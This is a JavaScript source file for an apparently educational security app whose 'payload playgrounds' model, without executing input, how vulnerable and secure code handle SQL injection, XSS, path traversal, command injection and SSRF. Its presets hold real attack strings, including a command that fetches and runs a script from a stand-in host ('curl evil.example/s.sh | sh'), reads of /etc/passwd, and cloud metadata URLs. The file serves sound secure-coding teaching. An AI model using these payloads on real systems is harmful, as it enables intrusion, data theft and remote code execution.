// Interactive "payload playgrounds". Nothing here executes attacker input: each playground
// *models* how the vulnerable and the secure code would interpret it, and explains the result.
// Each lab is { title, intro, label, presets, run(input) }, where run() returns
// { vulnerable, secure, vulnerableVerdict: { bad, text }, secureVerdict: { text } }; app.js
// (setupLab) renders it. CONTRIBUTING.md ("Add a payload lab") describes each property; the ids
// in the window.SCAPlaygrounds line at the end are read by the build, so keep it on one line.
(function () {
  const esc = (s) => String(s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");

  // ---------- SQL injection ----------
  // Scan the final SQL and mark which characters are inside string literals (data) vs. SQL code.
  function sqlScan(sql) {
    const kinds = [];
    let inStr = false;
    for (let i = 0; i < sql.length; i++) {
      const c = sql[i];
      if (!inStr && c === "-" && sql[i + 1] === "-") {
        for (; i < sql.length; i++) kinds.push("comment");
        break;
      }
      if (c === "'") {
        if (inStr && sql[i + 1] === "'") { kinds.push("str", "str"); i++; continue; }
        inStr = !inStr;
        kinds.push("quote");
        continue;
      }
      kinds.push(inStr ? "str" : "code");
    }
    return { kinds, unterminated: inStr };
  }

  const sqli = {
    title: "SQL injection lab",
    intro: "Type a username. See how the concatenated query is parsed — red characters came from you but ended up as SQL <em>code</em> instead of data.",
    label: "username",
    presets: ["alice", "' OR '1'='1' --", "x'; DROP TABLE users; --", "O'Brien"],
    run(input) {
      const prefix = "SELECT id, email FROM users WHERE username = '";
      const sql = prefix + input + "'";
      const { kinds, unterminated } = sqlScan(sql);
      let html = "";
      let injected = false;
      for (let i = 0; i < sql.length; i++) {
        const fromUser = i >= prefix.length && i < prefix.length + input.length;
        let cls = "pg-" + kinds[i];
        if (fromUser && kinds[i] !== "str") { cls += " pg-injected"; injected = true; }
        else if (fromUser) cls += " pg-user";
        html += `<span class="${cls}">${esc(sql[i])}</span>`;
      }
      let verdict;
      if (unterminated) verdict = { bad: true, text: "Syntax error: your input broke the string literal. Legitimate names with apostrophes crash naive code — and attackers learn the query is injectable." };
      else if (injected) verdict = { bad: true, text: "Injection: part of your input is now SQL code. The query's logic is attacker-controlled." };
      else verdict = { bad: false, text: "Your input stayed inside the string literal this time. String building is still unsafe — try another payload." };

      const secure = `<span class="pg-code">SELECT id, email FROM users WHERE username = </span><span class="pg-param">?</span>`;
      return {
        vulnerable: `<pre class="pg-out">${html}</pre>`,
        vulnerableVerdict: verdict,
        secure: `<pre class="pg-out">${secure}\n<span class="pg-comment">-- parameter 1 (always data, never parsed): </span><span class="pg-user">${esc(JSON.stringify(input))}</span></pre>`,
        secureVerdict: { bad: false, text: "The SQL text never changes. The database receives your input separately and compares it as a plain value." },
      };
    },
  };

  // ---------- XSS ----------
  function inspectDom(html) {
    const doc = new DOMParser().parseFromString(`<body>${html}</body>`, "text/html"); // inert: scripts don't run
    const findings = [];
    const walk = (el, depth) => {
      for (const child of el.children) {
        const attrs = [...child.attributes].map((a) => `${a.name}="${a.value}"`).join(" ");
        const handlers = [...child.attributes].filter((a) => /^on/i.test(a.name));
        const jsUrl = [...child.attributes].some((a) => /^\s*javascript:/i.test(a.value));
        const danger = child.tagName === "SCRIPT" || handlers.length > 0 || jsUrl;
        findings.push({ depth, text: `<${child.tagName.toLowerCase()}${attrs ? " " + attrs : ""}>`, danger });
        walk(child, depth + 1);
      }
    };
    walk(doc.body, 0);
    return findings;
  }

  function renderTree(findings) {
    if (!findings.length) return '<div class="pg-tree-empty">(text only — no elements)</div>';
    return findings.map((f) =>
      `<div class="pg-node ${f.danger ? "pg-danger" : ""}" style="padding-left:${f.depth * 16}px">${esc(f.text)}${f.danger ? ' <span class="pg-flag">⚠ runs script</span>' : ""}</div>`
    ).join("");
  }

  const escapeHtml = (s) => s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;").replace(/'/g, "&#39;");

  const xss = {
    title: "XSS lab",
    intro: "Type a name. We parse the resulting HTML in an inert document (nothing executes) and show which elements the browser would create.",
    label: "name",
    presets: ["Alice", "<b>bold</b>", "<img src=x onerror=alert(1)>", "<script>alert(1)</script>", "<a href=\"javascript:alert(1)\">win a prize</a>"],
    run(input) {
      const raw = `<h1>Hello, ${input}!</h1>`;
      const safe = `<h1>Hello, ${escapeHtml(input)}!</h1>`;
      const rawTree = inspectDom(raw);
      const safeTree = inspectDom(safe);
      const dangerous = rawTree.some((f) => f.danger);
      const extra = rawTree.length > 1;
      return {
        vulnerable: `<pre class="pg-out">${esc(raw)}</pre><div class="pg-tree-title">Elements the browser builds:</div>${renderTree(rawTree)}`,
        vulnerableVerdict: dangerous
          ? { bad: true, text: "Script execution: the browser would run attacker JavaScript in your site's origin (cookies, DOM, API calls)." }
          : extra
            ? { bad: true, text: "HTML injection: your input created real elements. One event-handler attribute away from script execution." }
            : { bad: false, text: "No markup in this input — but the code would render markup if you sent some. Try a preset." },
        secure: `<pre class="pg-out">${esc(safe)}</pre><div class="pg-tree-title">Elements the browser builds:</div>${renderTree(safeTree)}`,
        secureVerdict: { bad: false, text: "Encoded: < > & \" ' became entities, so the browser shows your input as text inside a single <h1>." },
      };
    },
  };

  // ---------- Path traversal ----------
  function normalizePosix(p) {
    const parts = [];
    for (const seg of p.split("/")) {
      if (!seg || seg === ".") continue;
      if (seg === "..") parts.pop();
      else parts.push(seg);
    }
    return "/" + parts.join("/");
  }
  const BASE = "/srv/app/files";
  const pathLab = {
    title: "Path traversal lab",
    intro: `Files are served from <code>${BASE}</code>. Type a file name and see where it really points.`,
    label: "file",
    presets: ["report.pdf", "../../../etc/passwd", "/etc/passwd", "....//....//....//etc/passwd", "img/../report.pdf"],
    run(input) {
      // Model of os.path.join / Path.Combine: an absolute second argument replaces the base.
      const joined = input.startsWith("/") ? input : `${BASE}/${input}`;
      // Model of a naive "remove ../ once" filter applied before joining
      const filtered = input.split("../").join("");
      const filteredJoined = filtered.startsWith("/") ? filtered : `${BASE}/${filtered}`;
      const resolved = normalizePosix(joined);
      const resolvedFiltered = normalizePosix(filteredJoined);
      const inside = (p) => p === BASE || p.startsWith(BASE + "/");
      const absNote = input.startsWith("/") ? '\n<span class="pg-comment"># absolute input: join() threw the base directory away</span>' : "";
      return {
        vulnerable:
          `<pre class="pg-out"><span class="pg-comment"># join(BASE, input)</span>\n${esc(joined)}${absNote}\n<span class="pg-comment"># what the OS opens</span>\n<span class="${inside(resolved) ? "pg-user" : "pg-injected"}">${esc(resolved)}</span>\n\n<span class="pg-comment"># with a naive  input.replaceAll("../", "")  filter (single pass)</span>\n<span class="${inside(resolvedFiltered) ? "pg-user" : "pg-injected"}">${esc(resolvedFiltered)}</span></pre>`,
        vulnerableVerdict: inside(resolved) && inside(resolvedFiltered)
          ? { bad: false, text: "This one stays inside the base directory. Try a preset that climbs out." }
          : { bad: true, text: "Escaped the base directory — the server would read a file it never meant to expose." },
        secure:
          `<pre class="pg-out"><span class="pg-comment"># resolve(BASE / input), then check the prefix</span>\n${esc(resolved)}\nstarts with "${BASE}/" ? <span class="${inside(resolved) ? "pg-user" : "pg-injected"}">${inside(resolved) ? "yes → serve file" : "no → 404"}</span></pre>`,
        secureVerdict: inside(resolved)
          ? { bad: false, text: "Resolved path is inside the base directory, so it's allowed." }
          : { bad: false, text: "Blocked: canonicalizing first means every trick (.., absolute paths, odd separators) is judged by where it really points." },
      };
    },
  };

  // ---------- OS command injection ----------
  function shellSplit(cmd) {
    // Very small model of how /bin/sh splits a line into separate commands.
    const commands = [];
    let cur = "";
    let quote = null;
    const subs = [];
    for (let i = 0; i < cmd.length; i++) {
      const c = cmd[i];
      if (quote) { cur += c; if (c === quote) quote = null; continue; }
      if (c === "'" || c === '"') { quote = c; cur += c; continue; }
      if (c === "$" && cmd[i + 1] === "(") {
        const end = cmd.indexOf(")", i);
        if (end > 0) subs.push(cmd.slice(i + 2, end));
      }
      if (c === "`") {
        const end = cmd.indexOf("`", i + 1);
        if (end > 0) subs.push(cmd.slice(i + 1, end));
      }
      const two = cmd.slice(i, i + 2);
      if (two === "&&" || two === "||") { commands.push(cur.trim()); cur = ""; i++; continue; }
      if (c === ";" || c === "|" || c === "\n" || c === "&") { commands.push(cur.trim()); cur = ""; continue; }
      cur += c;
    }
    commands.push(cur.trim());
    return { commands: commands.filter(Boolean), subs };
  }
  const HOST_RE = /^[A-Za-z0-9][A-Za-z0-9.-]{0,252}$/;
  const cmdLab = {
    title: "Command injection lab",
    intro: "The server runs <code>ping -c 1 &lt;host&gt;</code>. Type a host and see what a shell would actually execute.",
    label: "host",
    presets: ["8.8.8.8", "8.8.8.8; cat /etc/passwd", "x && curl evil.example/s.sh | sh", "$(whoami).example.com", "--help"],
    run(input) {
      const line = `ping -c 1 ${input}`;
      const { commands, subs } = shellSplit(line);
      const list = commands.map((c, i) => `<div class="pg-node ${i > 0 ? "pg-danger" : ""}">${i + 1}. ${esc(c)}${i > 0 ? ' <span class="pg-flag">⚠ attacker command</span>' : ""}</div>`).join("");
      const subList = subs.map((s) => `<div class="pg-node pg-danger">↳ $( ${esc(s)} ) runs first <span class="pg-flag">⚠ substitution</span></div>`).join("");
      const valid = HOST_RE.test(input);
      const argv = ["ping", "-c", "1", "--", input].map((a) => `<span class="pg-user">${esc(JSON.stringify(a))}</span>`).join(", ");
      return {
        vulnerable: `<pre class="pg-out">sh -c ${esc(JSON.stringify(line))}</pre><div class="pg-tree-title">Commands the shell runs:</div>${list}${subList}`,
        vulnerableVerdict: commands.length > 1 || subs.length
          ? { bad: true, text: "Injection: the shell executes commands you chose, with the web server's privileges." }
          : input.trim().startsWith("-")
            ? { bad: true, text: "No extra command, but your value starts with '-' so ping reads it as an option (argument injection)." }
            : { bad: false, text: "Only ping runs this time. Try a payload with ; && | or $( )." },
        secure: `<pre class="pg-out"><span class="pg-comment"># allow-list check: /^[A-Za-z0-9][A-Za-z0-9.-]{0,252}$/</span>\n${valid ? '<span class="pg-user">valid hostname</span>' : '<span class="pg-injected">rejected → 400 Bad Request</span>'}\n\n<span class="pg-comment"># if valid: execve("ping", [ ... ])  — no shell</span>\n[${argv}]</pre>`,
        secureVerdict: valid
          ? { bad: false, text: "Valid hostname, passed as one argument with no shell involved." }
          : { bad: false, text: "Rejected by validation. Even without it, the argv array would make ; && | plain characters in a single argument." },
      };
    },
  };

  // ---------- SSRF ----------
  function classifyIPv4(ip) {
    const [a, b] = ip.split(".").map(Number);
    if (a === 127) return "loopback (this server)";
    if (a === 10 || (a === 172 && b >= 16 && b <= 31) || (a === 192 && b === 168)) return "private network";
    if (a === 169 && b === 254) return "link-local — cloud metadata service lives at 169.254.169.254";
    if (a === 0) return "'this host' (0.0.0.0)";
    if (a === 100 && b >= 64 && b <= 127) return "carrier-grade NAT / shared space";
    if (a >= 224) return "multicast / reserved";
    return null;
  }
  const ssrfLab = {
    title: "SSRF lab",
    intro: "The server fetches the URL you give it. Watch how URL parsing normalizes tricky hosts — and what a resolved-IP check decides.",
    label: "url",
    presets: ["https://example.com/", "http://169.254.169.254/latest/meta-data/", "http://2130706433/", "http://0x7f.1/admin", "http://[::1]:6379/", "file:///etc/passwd"],
    run(input) {
      let url;
      try { url = new URL(input); } catch { url = null; }
      if (!url) {
        const v = { bad: false, text: "Not a valid URL — the fetch would fail." };
        return { vulnerable: `<pre class="pg-out">${esc(input)}</pre>`, vulnerableVerdict: v, secure: `<pre class="pg-out">rejected</pre>`, secureVerdict: v };
      }
      const host = url.hostname;
      let kind = null;
      if (/^\d+\.\d+\.\d+\.\d+$/.test(host)) kind = classifyIPv4(host);
      else if (host.startsWith("[")) kind = /^\[(::1|::)\]$/.test(host) ? "IPv6 loopback" : /^\[f[cd]/i.test(host) ? "IPv6 unique-local" : /^\[fe80/i.test(host) ? "IPv6 link-local" : /^\[::ffff:/i.test(host) ? "IPv4-mapped IPv6" : null;
      else if (host === "localhost" || host.endsWith(".localhost")) kind = "loopback name";
      const schemeOk = url.protocol === "http:" || url.protocol === "https:";
      const isName = !/^[\d.]+$/.test(host) && !host.startsWith("[");
      const normalizedNote = input.toLowerCase().includes(host) ? "" : `\n<span class="pg-comment"># note: the parser normalized the host to</span> <span class="pg-injected">${esc(host)}</span>`;
      const target = !schemeOk ? `non-HTTP scheme ${url.protocol} — reads local resources` : kind ? kind : isName ? "a DNS name — depends on what it resolves to" : "public address";
      const bad = !schemeOk || !!kind;
      return {
        vulnerable: `<pre class="pg-out">fetch(${esc(JSON.stringify(input))})\n<span class="pg-comment"># host:</span> ${esc(host || "(none)")}${normalizedNote}\n<span class="pg-comment"># destination:</span> <span class="${bad ? "pg-injected" : "pg-user"}">${esc(target)}</span></pre>`,
        vulnerableVerdict: bad
          ? { bad: true, text: "The server would make this request from inside your network, where these addresses are reachable." }
          : { bad: false, text: isName ? "A public-looking name — but attackers control DNS too (e.g. a name that resolves to 127.0.0.1). That's why you check the resolved IP." : "Public destination. Try a metadata or loopback preset." },
        secure: `<pre class="pg-out"><span class="pg-comment"># 1. scheme must be http/https</span>  ${schemeOk ? '<span class="pg-user">ok</span>' : '<span class="pg-injected">blocked</span>'}\n<span class="pg-comment"># 2. resolve host, reject private/loopback/link-local</span>  ${kind ? '<span class="pg-injected">blocked</span>' : isName ? "check after DNS lookup" : '<span class="pg-user">ok</span>'}\n<span class="pg-comment"># 3. connect to the validated IP, no redirects</span></pre>`,
        secureVerdict: bad
          ? { bad: false, text: "Blocked before any connection is made." }
          : { bad: false, text: "Allowed only if every resolved address is public — and the connection is pinned to that address." },
      };
    },
  };

  window.SCAPlaygrounds = { sqli, xss, path: pathLab, cmd: cmdLab, ssrf: ssrfLab };
})();
